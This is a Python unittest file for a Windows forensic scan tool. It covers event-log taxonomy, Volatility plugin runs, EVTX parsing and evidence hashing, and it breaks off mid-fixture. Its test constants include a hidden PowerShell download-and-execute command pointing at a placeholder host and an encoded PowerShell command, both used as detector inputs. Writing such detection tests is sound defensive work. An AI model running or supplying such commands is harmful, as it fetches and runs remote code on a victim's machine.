"""Live Machine Test: taxonomy, artifact hashing, tool availability and evidence."""
from __future__ import annotations

import hashlib
import importlib.util
import json
import os
import sqlite3
import sys
import tempfile
import time
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

TEST_DIR = Path(__file__).resolve().parent
if str(TEST_DIR) not in sys.path:
    sys.path.insert(0, str(TEST_DIR))

from support import (
    BACKEND_ROOT,
    CMD_FEATURE_NAMES,
    MODEL_FEATURES,
    CaptureEmitter,
    create_db,
    eventlog_payload,
    make_ctx,
    model_row,
    train_synthetic_model,
    write_csv,
)

import machine_scan
from capabilities import _volatility_binary
from context import (
    MEMORY_FULL_FEATURES,
    MEMORY_FULL_SCHEMA,
    MEMORY_PARTIAL_FEATURES,
    MEMORY_PARTIAL_SCHEMA,
    JobError,
    combine_engine_results,
    sha256_file,
    verdict_for,
)
from features import THRESHOLD_RECORD, derive_model_features
from machine_scan import (
    CMD_THRESHOLDS,
    PS_CIM_COMMAND,
    _ci_int,
    _ci_number,
    _decode_output,
    _iso,
    _parse_evtx_files,
    _parse_process_json,
    _parse_time,
    _partial_memory_features,
    _run_volatility,
    _safe_name,
    _terminate_process_tree,
    _write_artifact,
    run_machine_scan,
)
from taxonomy import (
    CHANNEL_EVENT_TO_FAMILY,
    CHANNEL_MARKERS,
    EVENT_TO_FAMILY,
    FAMILIES,
    SIGNAL_EVENT_IDS,
    SIGNALS,
    channel_key,
    event_signals,
    event_to_family,
)

ENCODED_COMMAND = (
    "powershell.exe -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="
)
BENIGN_COMMAND = "notepad.exe C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts"
HIDDEN_COMMAND = (
    "cmd.exe /c powershell -w hidden -nop -c iex "
    "(New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
)


def utc_iso(value: datetime) -> str:
    return value.astimezone(timezone.utc).isoformat(timespec="seconds").replace("+00:00", "Z")


class FakeVolatilityProcess:
    """Minimal Popen stand-in that writes canned bytes into redirected files."""

    def __init__(
        self,
        command: list[str],
        kwargs: dict,
        stdout: bytes,
        stderr: bytes,
        returncode: int,
        *,
        delay: float = 0.0,
        never: bool = False,
        pid: int | None = None,
    ):
        self.command = list(command)
        self.kwargs = kwargs
        self.pid = pid
        self.delay = delay
        self.never = never
        self.returncode = returncode
        self.killed = False
        self.wait_calls: list[float | None] = []
        self._started = time.monotonic()
        if stdout:
            kwargs["stdout"].write(stdout)
        if stderr:
            kwargs["stderr"].write(stderr)
        try:
            kwargs["stdout"].flush()
            kwargs["stderr"].flush()
        except Exception:  # noqa: BLE001
            pass

    def poll(self):
        if self.never:
            return None
        if self.returncode is None:
            return None
        if time.monotonic() - self._started < self.delay:
            return None
        return self.returncode

    def kill(self):
        self.killed = True
        self.never = False
        self.returncode = -9

    def wait(self, timeout=None):
        self.wait_calls.append(timeout)
        return self.returncode


class FakeVolatilityPopen:
    """Factory patched over machine_scan.subprocess.Popen for plugin runs."""

    def __init__(
        self,
        responder,
        *,
        delay: float = 0.0,
        never: bool = False,
        pid: int | None = None,
    ):
        self.responder = responder
        self.delay = delay
        self.never = never
        self.pid = pid
        self.instances: list[FakeVolatilityProcess] = []

    def __call__(self, command, **kwargs):
        response = self.responder(command) if callable(self.responder) else self.responder
        if isinstance(response, Exception):
            raise response
        if isinstance(response, tuple):
            stdout, stderr, returncode = response
        else:
            stdout, stderr, returncode = response, b"", 0
        process = FakeVolatilityProcess(
            list(command),
            kwargs,
            stdout,
            stderr,
            returncode,
            delay=self.delay,
            never=self.never,
            pid=self.pid,
        )
        self.instances.append(process)
        return process


def plugin_responder(responses: dict[str, bytes | tuple[bytes, bytes, int] | Exception]):
    """Respond to Volatility plugin commands based on the final plugin token."""

    def respond(command):
        plugin = command[-1]
        if plugin not in responses:
            raise AssertionError(f"unexpected plugin {plugin}")
        return responses[plugin]

    return respond


ALL_CURATED_WINDOWS_PLUGINS = [
    "windows.info",
    "windows.pslist",
    "windows.malfind",
    "windows.dlllist",
    "windows.handles",
    "windows.ldrmodules",
    "windows.psxview",
    "windows.modules",
    "windows.svcscan",
    "windows.callbacks",
    "windows.psscan",
    "windows.pstree",
    "windows.cmdline",
    "windows.netscan",
    "windows.netstat",
    "windows.privileges",
    "windows.modscan",
    "windows.driverscan",
    "windows.mutantscan",
    "windows.svclist",
    "windows.vadinfo",
    "windows.filescan",
]


def make_canned_eventlog_features(*, window_minutes: float = 10.0) -> dict:
    payload = eventlog_payload(
        total_events=300,
        window_minutes=window_minutes,
        baseline_total_events=100,
        baseline_minutes=window_minutes,
        signal_overrides={"injection": 2, "script_block": 4},
        baseline_signal_overrides={},
    )
    derived = derive_model_features(payload)
    return {
        **payload,
        "case": "scan-canned",
        "generated_at": "2026-01-01T00:10:00Z",
        "source": "unit-test",
        "window_start": "2026-01-01T00:00:00Z",
        "window_end": "2026-01-01T00:10:00Z",
        "windowed": True,
        "events_scanned": 512,
        "unparsed_timestamps": 0,
        "evtx_files": ["ch_01_security.evtx"],
        "failed_files": [],
        "baseline_start": "2025-12-31T23:50:00Z",
        "baseline_end": "2026-01-01T00:00:00Z",
        "baseline_available": True,
        "coverage": "4/7",
        "missing_families": ["account", "persistence", "lateral"],
        "derived_features": derived,
    }


class TaxonomyTests(unittest.TestCase):
    def test_families_and_signals_contract(self):
        self.assertEqual(
            FAMILIES,
            ["auth", "process", "account", "persistence", "scripting", "lateral", "antiforensics"],
        )
        self.assertEqual(
            SIGNALS,
            [
                "injection",
                "process_access",
                "script_block",
                "service_install",
                "task_register",
                "defender",
                "defender_config",
                "wmi",
                "log_clear",
            ],
        )
        self.assertEqual(list(SIGNAL_EVENT_IDS), SIGNALS)

    def test_channel_key_markers(self):
        cases = [
            ("Microsoft-Windows-Sysmon/Operational", "sysmon"),
            ("Microsoft-Windows-Windows Defender/Operational", "defender"),
            ("Microsoft-Windows-Firewall/Operational", "firewall"),
            ("Microsoft-Windows-Bits-Client/Operational", "bits"),
            ("Microsoft-Windows-WMI-Activity/Operational", "wmi"),
            ("Microsoft-Windows-WinRM/Operational", "winrm"),
            ("Microsoft-Windows-TaskScheduler/Operational", "taskscheduler"),
            ("Microsoft-Windows-PowerShell/Operational", "powershell"),
            (
                "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
                "rdp",
            ),
            ("Security", "security"),
            ("System", "system"),
            ("Application", "application"),
            ("Unknown/Channel", None),
            ("", None),
            (None, None),
        ]
        for channel, expected in cases:
            with self.subTest(channel=channel):
                self.assertEqual(channel_key(channel), expected)

    def test_event_family_mapping_with_channel_override(self):
        self.assertEqual(event_to_family(4624, "Security"), "auth")
        self.assertEqual(event_to_family(4624, None), "auth")
        self.assertEqual(event_to_family(4688, "Security"), "process")
        self.assertEqual(event_to_family(8, "Microsoft-Windows-Sysmon/Operational"), "process")
        self.assertEqual(event_to_family(1102, "Security"), "antiforensics")
        self.assertEqual(event_to_family(1102, "System"), "antiforensics")
        self.assertEqual(event_to_family(104, "System"), "antiforensics")
        self.assertEqual(event_to_family(104, "Security"), "other")
        self.assertEqual(event_to_family(4104, "Microsoft-Windows-PowerShell/Operational"), "scripting")
        self.assertEqual(event_to_family(4104, None), "other")
        self.assertEqual(event_to_family(7045, "System"), "persistence")
        self.assertEqual(event_to_family(4698, "Security"), "persistence")
        self.assertEqual(event_to_family(5140, "Security"), "lateral")
        self.assertEqual(event_to_family(1116, "Microsoft-Windows-Windows Defender/Operational"), "antiforensics")
        self.assertEqual(event_to_family(5857, "Microsoft-Windows-WMI-Activity/Operational"), "scripting")
        self.assertEqual(event_to_family(99999, "Security"), "other")
        self.assertEqual(event_to_family(99999), "other")

    def test_event_signal_mapping_requires_channel_and_event(self):
        cases = [
            (8, "Microsoft-Windows-Sysmon/Operational", ["injection"]),
            (25, "Microsoft-Windows-Sysmon/Operational", ["injection"]),
            (10, "Microsoft-Windows-Sysmon/Operational", ["process_access"]),
            (4103, "Microsoft-Windows-PowerShell/Operational", ["script_block"]),
            (4104, "Microsoft-Windows-PowerShell/Operational", ["script_block"]),
            (4697, "Security", ["service_install"]),
            (7045, "System", ["service_install"]),
            (7040, "System", ["service_install"]),
            (4698, "Security", ["task_register"]),
            (106, "Microsoft-Windows-TaskScheduler/Operational", ["task_register"]),
            (1116, "Microsoft-Windows-Windows Defender/Operational", ["defender"]),
            (1119, "Microsoft-Windows-Windows Defender/Operational", ["defender"]),
            (5001, "Microsoft-Windows-Windows Defender/Operational", ["defender_config"]),
            (5857, "Microsoft-Windows-WMI-Activity/Operational", ["wmi"]),
            (19, "Microsoft-Windows-Sysmon/Operational", ["wmi"]),
            (1102, "Security", ["log_clear"]),
            (104, "System", ["log_clear"]),
            (8, None, []),
            (8, "Security", []),
            (4624, "Security", []),
            (4104, "Security", []),
        ]
        for event_id, channel, expected in cases:
            with self.subTest(event_id=event_id, channel=channel):
                self.assertEqual(event_signals(event_id, channel), expected)

    def test_taxonomy_matches_backend_tables(self):
        if not BACKEND_ROOT.is_dir():
            self.skipTest("backend directory is absent; parity check skipped")
        backend_str = str(BACKEND_ROOT)
        if backend_str not in sys.path:
            sys.path.insert(0, backend_str)
        try:
            from app.parsers import eventlog_parser as backend_parser
        except Exception as error:  # noqa: BLE001 - optional dependency
            self.skipTest(f"backend parser unavailable for parity: {error}")
        self.assertEqual(FAMILIES, backend_parser.FAMILIES)
        self.assertEqual(SIGNALS, backend_parser.SIGNALS)
        self.assertEqual(SIGNAL_EVENT_IDS, backend_parser.SIGNAL_EVENT_IDS)
        self.assertEqual(EVENT_TO_FAMILY, backend_parser.EVENT_TO_FAMILY)
        self.assertEqual(CHANNEL_EVENT_TO_FAMILY, backend_parser.CHANNEL_EVENT_TO_FAMILY)
        self.assertEqual(tuple(CHANNEL_MARKERS), tuple(backend_parser.CHANNEL_MARKERS))
        sample_channels = [
            "Security",
            "System",
            "Application",
            "Microsoft-Windows-Sysmon/Operational",
            "Microsoft-Windows-Windows Defender/Operational",
            "Microsoft-Windows-PowerShell/Operational",
            "Microsoft-Windows-TaskScheduler/Operational",
            "Microsoft-Windows-WMI-Activity/Operational",
            "Microsoft-Windows-Bits-Client/Operational",
            "Microsoft-Windows-WinRM/Operational",
            "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
            "Microsoft-Windows-Firewall/Operational",
            "Unknown/Channel",
            None,
            "",
        ]
        for channel in sample_channels:
            with self.subTest(channel=channel):
                self.assertEqual(channel_key(channel), backend_parser.channel_key(channel))
        sample_ids = [
            4624, 4625, 4688, 1102, 1100, 7045, 7040, 4697, 4698, 1116, 5001,
            5857, 4103, 4104, 8, 10, 19, 25, 104, 99999,
        ]
        for channel in sample_channels[:12]:
            for event_id in sample_ids:
                with self.subTest(channel=channel, event_id=event_id):
                    self.assertEqual(
                        event_to_family(event_id, channel),
                        backend_parser.event_to_family(event_id, channel),
                    )
                    self.assertEqual(
                        event_signals(event_id, channel),
                        backend_parser.event_signals(event_id, channel),
                    )


class UtilityTests(unittest.TestCase):
    def test_decode_output(self):
        self.assertEqual(_decode_output(b""), "")
        self.assertEqual(_decode_output(b"plain ascii"), "plain ascii")
        self.assertEqual(_decode_output("héllo".encode("utf-8-sig")), "héllo")
        self.assertEqual(_decode_output("wide ✓".encode("utf-16")), "wide ✓")
        self.assertEqual(_decode_output(b"caf\xe9"), "café")

    def test_safe_name(self):
        self.assertEqual(_safe_name("Microsoft-Windows/Sysmon Operational"), "Microsoft-Windows_Sysmon_Operational")
        self.assertEqual(_safe_name("  ...hidden...  "), "hidden")
        self.assertEqual(_safe_name("///"), "channel")
        self.assertEqual(_safe_name(""), "channel")
        self.assertEqual(len(_safe_name("a" * 200)), 60)
        self.assertEqual(_safe_name("name:with*chars?"), "name_with_chars")

    def test_parse_time_and_iso(self):
        utc = timezone.utc
        self.assertIsNone(_parse_time(None))
        self.assertIsNone(_parse_time(""))
        self.assertIsNone(_parse_time("not a timestamp"))
        self.assertIsNone(_parse_time(12345))
        parsed = _parse_time("2026-01-02T03:04:05Z")
        self.assertEqual(parsed, datetime(2026, 1, 2, 3, 4, 5, tzinfo=utc))
        fractional = _parse_time("2026-01-02T03:04:05.1234567Z")
        self.assertEqual(fractional, datetime(2026, 1, 2, 3, 4, 5, 123456, tzinfo=utc))
        naive = _parse_time("2026-01-02 03:04:05")
        self.assertEqual(naive, datetime(2026, 1, 2, 3, 4, 5, tzinfo=utc))
        suffix = _parse_time("2026-01-02 03:04:05 UTC")
        self.assertEqual(suffix, datetime(2026, 1, 2, 3, 4, 5, tzinfo=utc))
        offset = _parse_time("2026-01-02T05:04:05+02:00")
        self.assertEqual(offset, datetime(2026, 1, 2, 3, 4, 5, tzinfo=utc))
        aware = datetime(2026, 1, 2, 3, 4, 5, tzinfo=utc)
        self.assertEqual(_parse_time(aware), aware)
        self.assertEqual(_iso(aware), "2026-01-02T03:04:05Z")
        self.assertIsNone(_iso(None))

    def test_parse_process_json(self):
        self.assertEqual(_parse_process_json(""), [])
        self.assertEqual(_parse_process_json("   \n"), [])
        self.assertEqual(_parse_process_json('{"ProcessId": 4}'), [{"ProcessId": 4}])
        parsed = _parse_process_json('[{"ProcessId": 1}, "junk", 2, {"ProcessId": 3}]')
        self.assertEqual(parsed, [{"ProcessId": 1}, {"ProcessId": 3}])
        with self.assertRaises(json.JSONDecodeError):
            _parse_process_json("{not json")
        for text in ('"text"', "42", "true", "null"):
            with self.subTest(text=text):
                with self.assertRaises(ValueError) as context:
                    _parse_process_json(text)
                self.assertIn("unexpected JSON shape", str(context.exception))

    def test_numeric_coercion_helpers(self):
        self.assertEqual(_ci_int({"PID": "42.0"}, "PID"), 42)
        self.assertEqual(_ci_int({"pid": 7}, "PID"), 7)
        self.assertEqual(_ci_int({"PID": True}, "PID"), 1)
        self.assertEqual(_ci_int({"PID": None}, "PID"), -1)
        self.assertEqual(_ci_int({"PID": "bad"}, "PID", default=-2), -2)
        self.assertEqual(_ci_int({}, "PID", default=0), 0)
        self.assertEqual(_ci_number(True), 1.0)
        self.assertEqual(_ci_number(False), 0.0)
        self.assertEqual(_ci_number(None), 0.0)
        self.assertEqual(_ci_number(" 2.5 "), 2.5)
        self.assertEqual(_ci_number("nan"), 0.0)
        self.assertEqual(_ci_number("inf"), 0.0)
        self.assertEqual(_ci_number("bad"), 0.0)

    def test_partial_memory_features_formulas(self):
        pslist = [
            {"PID": "4", "PPID": "0", "Threads": "8", "Handles": "40"},
            {"pid": 100, "ppid": 4, "Threads": 12, "Handles": 100},
            {"PID": 200, "PPID": -1, "Threads": 20, "Handles": 160},
        ]
        malfind = [
            {"PID": 100, "CommitCharge": 4096, "Protection": "PAGE_EXECUTE_READWRITE"},
            {"PID": 100, "CommitCharge": "2048", "Protection": "PAGE_EXECUTE_READ"},
            {"Pid": 300, "CommitCharge": 1024, "Protection": "execute_readwrite"},
        ]
        features = _partial_memory_features(pslist, malfind)
        self.assertEqual(list(features), MEMORY_PARTIAL_FEATURES)
        self.assertEqual(features["pslist.nproc"], 3.0)
        self.assertEqual(features["pslist.nppid"], 2.0)
        self.assertAlmostEqual(features["pslist.avg_threads"], 40.0 / 3.0)
        self.assertAlmostEqual(features["pslist.avg_handlers"], 100.0)
        self.assertEqual(features["handles.nhandles"], 300.0)
        self.assertAlmostEqual(features["handles.avg_handles_per_proc"], 100.0)
        self.assertEqual(features["malfind.ninjections"], 3.0)
        self.assertEqual(features["malfind.commitCharge"], 7168.0)
        self.assertEqual(features["malfind.protection"], 2.0)
        self.assertEqual(features["malfind.uniqueInjections"], 2.0)
        self.assertTrue(all(isinstance(value, float) for value in features.values()))

        empty = _partial_memory_features([], [])
        self.assertEqual(list(empty), MEMORY_PARTIAL_FEATURES)
        self.assertTrue(all(value == 0.0 for value in empty.values()))
        ps_only = _partial_memory_features(
            [{"PID": 1, "PPID": 0, "Threads": 2, "Handles": 4}], []
        )
        self.assertEqual(ps_only["pslist.nproc"], 1.0)
        self.assertEqual(ps_only["pslist.nppid"], 1.0)
        self.assertEqual(ps_only["pslist.avg_threads"], 2.0)
        self.assertEqual(ps_only["malfind.ninjections"], 0.0)

    def test_run_volatility_output_shapes_and_errors(self):
        fake = FakeVolatilityPopen(b'{"PID": 4}')
        with mock.patch.object(machine_scan.subprocess, "Popen", side_effect=fake):
            self.assertEqual(
                _run_volatility("vol.exe", [], Path("dump.raw"), "windows.pslist", timeout=12),
                [{"PID": 4}],
            )
        process = fake.instances[0]
        self.assertEqual(
            process.command,
            ["vol.exe", "-f", "dump.raw", "-r", "json", "windows.pslist"],
        )
        self.assertEqual(process.kwargs["stdin"], machine_scan.subprocess.DEVNULL)
        self.assertNotIn("capture_output", process.kwargs)
        if os.name == "nt":
            self.assertEqual(
                process.kwargs["creationflags"],
                getattr(machine_scan.subprocess, "CREATE_NEW_PROCESS_GROUP", 0),
            )
        else:
            self.assertTrue(process.kwargs["start_new_session"])

        with mock.patch.object(
            machine_scan.subprocess,
            "Popen",
            side_effect=FakeVolatilityPopen(b'[{"PID": 1}, "skip", {"PID": 2}]'),
        ):
            self.assertEqual(_run_volatility("vol.exe", [], Path("d"), "p"), [{"PID": 1}, {"PID": 2}])

        line_fake = FakeVolatilityPopen(b'{"PID": 1}\n{"PID": 2}\n\n')
        with mock.patch.object(machine_scan.subprocess, "Popen", side_effect=line_fake):
            self.assertEqual(
                _run_volatility("vol.exe", ["vol.py"], Path("d"), "p"),
                [{"PID": 1}, {"PID": 2}],
            )
            self.assertEqual(
                line_fake.instances[0].command,
                ["vol.exe", "vol.py", "-f", "d", "-r", "json", "p"],
            )

        with mock.patch.object(
            machine_scan.subprocess, "Popen", side_effect=FakeVolatilityPopen(b"")
        ):
            self.assertEqual(_run_volatility("vol.exe", [], Path("d"), "p"), [])

        with mock.patch.object(
            machine_scan.subprocess,
            "Popen",
            side_effect=FakeVolatilityPopen((b"", b"invalid image", 1)),
        ):
            with self.assertRaises(RuntimeError) as context:
                _run_volatility("vol.exe", [], Path("d"), "p")
            self.assertIn("invalid image", str(context.exception))

        with mock.patch.object(
            machine_scan.subprocess,
            "Popen",
            side_effect=FakeVolatilityPopen((b"", b"", 3)),
        ):
            with self.assertRaises(RuntimeError) as context:
                _run_volatility("vol.exe", [], Path("d"), "p")
            self.assertIn("exited with code 3", str(context.exception))

        with mock.patch.object(
            machine_scan.subprocess,
            "Popen",
            side_effect=FakeVolatilityPopen(b"not json at all\n"),
        ):
            with self.assertRaises(ValueError) as context:
                _run_volatility("vol.exe", [], Path("d"), "p")
            self.assertIn("did not emit JSON", str(context.exception))

        beats: list[tuple[float, int]] = []
        slow_fake = FakeVolatilityPopen(b'{"PID": 4}', delay=0.16)
        with mock.patch.object(machine_scan.subprocess, "Popen", side_effect=slow_fake):
            rows = _run_volatility(
                "vol.exe",
                [],
                Path("d"),
                "windows.pslist",
                timeout=5,
                heartbeat=lambda elapsed, limit: beats.append((elapsed, limit)),
                heartbeat_interval=0.04,
            )
        self.assertEqual(rows, [{"PID": 4}])
        self.assertGreaterEqual(len(beats), 1)
        self.assertEqual(beats[0][1], 5)
        self.assertGreater(beats[0][0], 0.0)

    def test_run_volatility_timeout_output_cap_and_tree_cleanup(self):
        timed_fake = FakeVolatilityPopen(b"", never=True)
        with mock.patch.object(machine_scan.subprocess, "Popen", side_effect=timed_fake):
            with self.assertRaises(RuntimeError) as context:
                _run_volatility(
                    "vol.exe", [], Path("d"), "windows.pslist", timeout=0.05
                )
        self.assertIn("timed out after 0.05 seconds", str(context.exception))
        timed_process = timed_fake.instances[0]
        self.assertTrue(timed_process.killed)
        self.assertTrue(timed_process.wait_calls)

        # Use a still-running process so the cap must terminate it rather than
        # only rejecting the output after a normal exit.
        cap_fake = FakeVolatilityPopen((b"x" * 64, b"", None), never=True)
        with mock.patch.object(machine_scan.subprocess, "Popen", side_effect=cap_fake):
            with self.assertRaises(RuntimeError) as context:
                _run_volatility(
                    "vol.exe",
                    [],
                    Path("d"),
                    "windows.malfind",
                    timeout=5,
                    max_output_bytes=16,
                )
        self.assertIn("exceeded the 16-byte output cap", str(context.exception))
        self.assertIn("windows.malfind", str(context.exception))
        self.assertTrue(cap_fake.instances[0].killed)

        stderr_cap_fake = FakeVolatilityPopen((b"", b"e" * 64, None), never=True)
        with mock.patch.object(machine_scan.subprocess, "Popen", side_effect=stderr_cap_fake):
            with self.assertRaises(RuntimeError) as context:
                _run_volatility(
                    "vol.exe", [], Path("d"), "windows.pslist", timeout=5, max_output_bytes=16
                )
        self.assertIn("output cap", str(context.exception))
        self.assertTrue(stderr_cap_fake.instances[0].killed)

        tree_process = FakeVolatilityProcess(
            ["vol.exe"], {"stdout": SimpleNamespace(write=lambda _: None, flush=lambda: None),
                          "stderr": SimpleNamespace(write=lambda _: None, flush=lambda: None)},
            b"", b"", None, never=True, pid=4321,
        )
        with mock.patch.object(machine_scan.os, "name", "nt"), mock.patch.object(
            machine_scan.subprocess, "run", return_value=SimpleNamespace(returncode=0)
        ) as taskkill:
            _terminate_process_tree(tree_process, timeout=4.0)
        self.assertEqual(
            taskkill.call_args.args[0],
            ["taskkill", "/PID", "4321", "/T", "/F"],
        )
        self.assertEqual(taskkill.call_args.kwargs["timeout"], 4.0)
        self.assertTrue(tree_process.killed)

        posix_process = FakeVolatilityProcess(
            ["vol.exe"], {"stdout": SimpleNamespace(write=lambda _: None, flush=lambda: None),
                          "stderr": SimpleNamespace(write=lambda _: None, flush=lambda: None)},
            b"", b"", None, never=True, pid=4321,
        )
        with mock.patch.object(machine_scan.os, "name", "posix"), mock.patch.object(
            machine_scan.os, "getpgid", return_value=4321, create=True
        ), mock.patch.object(machine_scan.os, "killpg", create=True) as killpg:
            _terminate_process_tree(posix_process, timeout=1.0)
        killpg.assert_called_once_with(
            4321, getattr(machine_scan.signal, "SIGKILL", machine_scan.signal.SIGTERM)
        )
        self.assertTrue(posix_process.killed)

    def test_write_artifact_hashes_and_logs(self):
        with tempfile.TemporaryDirectory() as directory:
            workspace = Path(directory)
            evidence_dir = workspace / "evidence" / "scan-1"
            evidence_dir.mkdir(parents=True)
            ctx = make_ctx(workspace, emitter=CaptureEmitter("art-job"))
            artifacts: list[dict] = []
            record = _write_artifact(
                ctx, evidence_dir, artifacts, "data.json", {"a": "café"}, "json", engine="cmdline"
            )
            path = evidence_dir / "data.json"
            payload = path.read_bytes()
            self.assertEqual(payload, json.dumps({"a": "café"}, indent=2, ensure_ascii=False).encode("utf-8"))
            self.assertEqual(record["name"], "data.json")
            self.assertEqual(record["path"], str(path))
            self.assertEqual(record["engine"], "cmdline")
            self.assertEqual(record["kind"], "json")
            self.assertEqual(record["sha256"], hashlib.sha256(payload).hexdigest())
            self.assertEqual(record["size_bytes"], len(payload))
            self.assertEqual(artifacts, [record])

            text_record = _write_artifact(ctx, evidence_dir, artifacts, "note.txt", "hello ✓", "text")
            self.assertEqual((evidence_dir / "note.txt").read_text(encoding="utf-8"), "hello ✓")
            self.assertEqual(text_record["engine"], None)
            self.assertEqual(len(artifacts), 2)

            bytes_record = _write_artifact(ctx, evidence_dir, artifacts, "raw.bin", b"\x00\x01\x02", "raw")
            self.assertEqual((evidence_dir / "raw.bin").read_bytes(), b"\x00\x01\x02")
            self.assertEqual(bytes_record["size_bytes"], 3)

            list_record = _write_artifact(ctx, evidence_dir, artifacts, "list.json", [1, {"b": 2}], "json")
            self.assertEqual(json.loads((evidence_dir / "list.json").read_text(encoding="utf-8")), [1, {"b": 2}])
            self.assertEqual(len(artifacts), 4)
            self.assertTrue(all(event["job_id"] == "art-job" for event in ctx.emit.events))
            self.assertEqual(len(ctx.emit.of_type("log")), 4)


class ParseEvtxFilesTests(unittest.TestCase):
    @unittest.skipUnless(importlib.util.find_spec("evtx") is not None, "python-evtx not installed")
    def test_parse_evtx_windows_baseline_and_fallbacks(self):
        import evtx

        base = datetime(2026, 1, 1, 12, 0, 0, tzinfo=timezone.utc)
        window_start = base
        window_end = base + timedelta(minutes=10)
        baseline_start = base - timedelta(minutes=10)
        baseline_end = base
        evidence_dir = Path("C:/tmp/evidence")
        in_window_ts = (base + timedelta(minutes=2)).strftime("%Y-%m-%dT%H:%M:%S.1234567Z")
        in_window_ts2 = (base + timedelta(minutes=3)).strftime("%Y-%m-%dT%H:%M:%S.0000000Z")
        baseline_ts = (base - timedelta(minutes=5)).strftime("%Y-%m-%dT%H:%M:%S.0000000Z")
        outside_ts = (base - timedelta(minutes=30)).strftime("%Y-%m-%dT%H:%M:%S.0000000Z")

        def event_json(event_id, channel=None):
            system: dict = {"EventID": event_id}
            if channel is not None:
                system["Channel"] = channel
            return json.dumps({"Event": {"System": system}})

        records_by_name = {
            "security.evtx": [
                {"timestamp": in_window_ts, "data": event_json(4688, "Security")},
                {"timestamp": baseline_ts, "data": event_json(4624, "Security")},
                {"timestamp": outside_ts, "data": event_json(4624, "Security")},
                {"timestamp": None, "data": event_json(4624, "Security")},
                {"timestamp": in_window_ts, "data": "not-json"},
            ],
            "sysmon.evtx": [
                {"timestamp": in_window_ts2, "data": event_json(8, "Microsoft-Windows-Sysmon/Operational")},
                {"timestamp": baseline_ts, "data": event_json(7045, "System")},
                {"timestamp": in_window_ts, "data": event_json(9999, "Security")},
                {"timestamp": in_window_ts, "data": event_json(4104, None)},
            ],
            "other.evtx": [
                {"timestamp": baseline_ts, "data": event_json(5857, "Microsoft-Windows-WMI-Activity/Operational")},
                {"timestamp": in_window_ts, "data": event_json({"#text": "4688"}, "Security")},
            ],
        }

        class FakeParser:
            def __init__(self, path_str):
                self.name = Path(path_str).name

            def records_json(self):
                if self.name == "bad.evtx":
                    raise RuntimeError("corrupt evtx")
                return iter(records_by_name[self.name])

        files = [
            (Path("security.evtx"), "Security"),
            (Path("bad.evtx"), "Security"),
            (Path("sysmon.evtx"), "Sysmon"),
            (Path("other.evtx"), "Microsoft-Windows-PowerShell/Operational"),
        ]
        with mock.patch.object(evtx, "PyEvtxParser", FakeParser):
            features = _parse_evtx_files(
                files,
                scan_id="scan-1",
                evidence_dir=evidence_dir,
                window_start=window_start,
                window_end=window_end,
                baseline_start=baseline_start,
                baseline_end=baseline_end,
                window_minutes=10.0,
            )
        self.assertIsNotNone(features)
        # security.evtx has 5 records, sysmon 4, other 2 = 11 parsed attempts.
        self.assertEqual(features["events_scanned"], 11)
        self.assertEqual(features["unparsed_timestamps"], 1)
        self.assertEqual(features["failed_files"], ["bad.evtx"])
        self.assertEqual(
            features["evtx_files"],
            ["bad.evtx", "other.evtx", "security.evtx", "sysmon.evtx"],
        )
        # Window: 4688, 8, 9999, 4104 (sysmon fallback channel) + 4688 in other.evtx = 5.
        self.assertEqual(features["total_events"], 5)
        self.assertEqual(
            features["family_totals"],
            {
                "auth": 0,
                "process": 3,
                "account": 0,
                "persistence": 0,
                "scripting": 0,
                "lateral": 0,
                "antiforensics": 0,
            },
        )
        self.assertEqual(features["signals"]["injection"], 1)
        self.assertEqual(features["signals"]["script_block"], 0)
        self.assertEqual(features["baseline_total_events"], 3)
        self.assertEqual(features["baseline_family_totals"]["auth"], 1)
        self.assertEqual(features["baseline_family_totals"]["persistence"], 1)
        self.assertEqual(features["baseline_family_totals"]["scripting"], 1)
        self.assertEqual(features["baseline_signals"]["service_install"], 1)
        self.assertEqual(features["baseline_signals"]["wmi"], 1)
        self.assertTrue(features["baseline_available"])
        self.assertEqual(features["window_minutes"], 10.0)
        self.assertEqual(features["baseline_minutes"], 10.0)
        self.assertEqual(features["window_start"], "2026-01-01T12:00:00Z")
        self.assertEqual(features["window_end"], "2026-01-01T12:10:00Z")
        self.assertEqual(features["baseline_start"], "2026-01-01T11:50:00Z")
        self.assertEqual(features["baseline_end"], "2026-01-01T12:00:00Z")
        self.assertEqual(features["case"], "scan-1")
        self.assertEqual(features["source"], str(evidence_dir))
        self.assertEqual(features["coverage"], "1/7")
        self.assertEqual(
            features["missing_families"],
            ["auth", "account", "persistence", "scripting", "lateral", "antiforensics"],
        )
        expected_derived = derive_model_features(
            {
                "total_events": 5,
                "window_minutes": 10.0,
                "family_totals": features["family_totals"],
                "signals": features["signals"],
                "baseline_total_events": 3,
                "baseline_minutes": 10.0,
                "baseline_family_totals": features["baseline_family_totals"],
                "baseline_signals": features["baseline_signals"],
            }
        )
        for name, value in expected_derived.items():
            self.assertAlmostEqual(features["derived_features"][name], value, places=10, msg=name)

        with mock.patch.object(evtx, "PyEvtxParser", FakeParser):
            all_failed = _parse_evtx_files(
                [(Path("bad.evtx"), "Security")],
                scan_id="scan-2",
                evidence_dir=evidence_dir,
                window_start=window_start,
                window_end=window_end,
                baseline_start=baseline_start,
                baseline_end=baseline_end,
                window_minutes=10.0,
            )
        self.assertIsNone(all_failed)


class MachineScanFixture(unittest.TestCase):
    """Shared temporary workspace, DB and three active synthetic models."""

    @classmethod
    def setUpClass(cls):
        cls._tmp = tempfile.TemporaryDirectory()
        cls.addClassCleanup(cls._tmp.cleanup)
        cls.workspace = Path(cls._tmp.name) / "workspace"
        cls.workspace.mkdir(parents=True, exist_ok=True)
        models_dir = cls.workspace / "models"
        cls.eventlog_model_path = train_synthetic_model(
            models_dir / "eventlog_model.json", MODEL_FEATURES
        )
        cls.memory_model_path = train_synthetic_model(
            models_dir / "memory_model.json", MEMORY_PARTIAL_FEATURES
        )
        cls.cmdline_model_path = train_synthetic_model(
            models_dir / "cmdline_model.json", CMD_FEATURE_NAMES
        )
        cls.db_path = cls.workspace / "workstation.db"
        create_db(
            cls.db_path,
            cases=[{"id": 1, "name": "ExistingCase", "label": 1}],
            models=[
                model_row(
                    10,
                    "eventlog",
                    cls.eventlog_model_path,
                    version="eventlog-test-v2",
                    validation_status="validated_oof",
